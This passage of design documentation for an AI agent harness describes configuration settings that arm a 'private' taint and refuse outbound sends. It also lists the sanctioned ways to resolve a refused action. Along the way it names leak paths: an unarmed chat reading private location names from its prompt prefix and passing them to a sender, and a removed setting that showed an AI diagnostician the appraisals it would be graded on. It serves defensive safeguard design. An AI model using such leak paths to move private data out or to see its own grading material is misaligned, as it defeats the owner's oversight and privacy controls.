| `[agent] appraisals_in_brief` | on | **Removed; the key is still accepted and ignored.** It handed the nightly diagnostician the clean appraisals of the episodes its candidate would be measured on (`APPRAISAL-WIRING-DESIGN.md` L8, 2f). A brief carrying one opened the conversation `private` (R38). `mecha harness ruminate` was the only caller and was removed on 2026-12-14; `mecha diagnose` never carried appraisals, so its taint and its tools are unchanged. `Taint::arm_for_content` still arms `private` off a transcript that holds the section's stem (`diagnose::APPRAISAL_STEM`), so a session recorded before the removal resumes armed. A config file that sets it `false` is told once that it does nothing. The stage lever keeps its name, so a stored manifest naming it in `stages_off` still loads; it switches nothing. |
| Locking a library style, location or outfit (`mecha imagelib lock`) | unlocked | **Keeps its name out of conversations' prefixes.** `image_generate`'s description lists approved, unlocked style names, and `video_generate`'s schema lists approved, unlocked location and outfit names (`IMAGE-COMPILER-DESIGN.md` §9.5, L5), in every chat that can draw (persona and incognito included) or film (persona included), with nothing armed: both tools declare `Capabilities::default()`. So an unarmed conversation can read those names from its own prefix and hand them to a `Chosen` sender. A style name is a rendering idiom; a location's name may be a place the owner goes. **Owned by: the lock**, the owner's lever for a name they don't want listed; a locked entry still resolves when named, since the lock is for browsing. Costs: an unlisted name is used only when someone says it. |
| `[video] guide_addendum` | unset | Appends the owner's own notes file to `video_prompt_guide`'s answer. **Setting it arms `private`** for any conversation that reads the guide, persona chats included: the notes are the owner's text, kept out of the repository because of what they say, and returned verbatim, as `image_library` arms for owner text. **Owned by: `VideoPromptGuide::capabilities`**, which arms whenever the path is set, readable or not. Costs: a conversation that read the guide and then reads anything external has `Egress::Chosen` sends refused, and with `block_sends_after_private` on, every send from that call onward. Unset, the guide is the shipped text and arms nothing. |
| `subagent trusted_output` without shape | — | Refuses to construct. This is not a switch; it is the hole that used to be one. |

## What to do when something is refused

The refusal itself now says — that is `denial_remedy`. But the general moves,
in order of preference: confine it (channel 1), stage it (channel 2, sends),
reach for the blind route the refusal names (channel 2b), delegate it before
the conversation arms (channel 2, reads), shape it (channel 4) — and only then
`trifecta = "ask"`, which puts a human where a structure should have been.

And if the complaint is *"I cannot search the web once I have read my mail"*:
that is fixed, and the fix is channel 2b rather than a switch. If it still
happens, you have no blind backend configured, or
`block_sends_after_private` is on, and the refusal text says which.
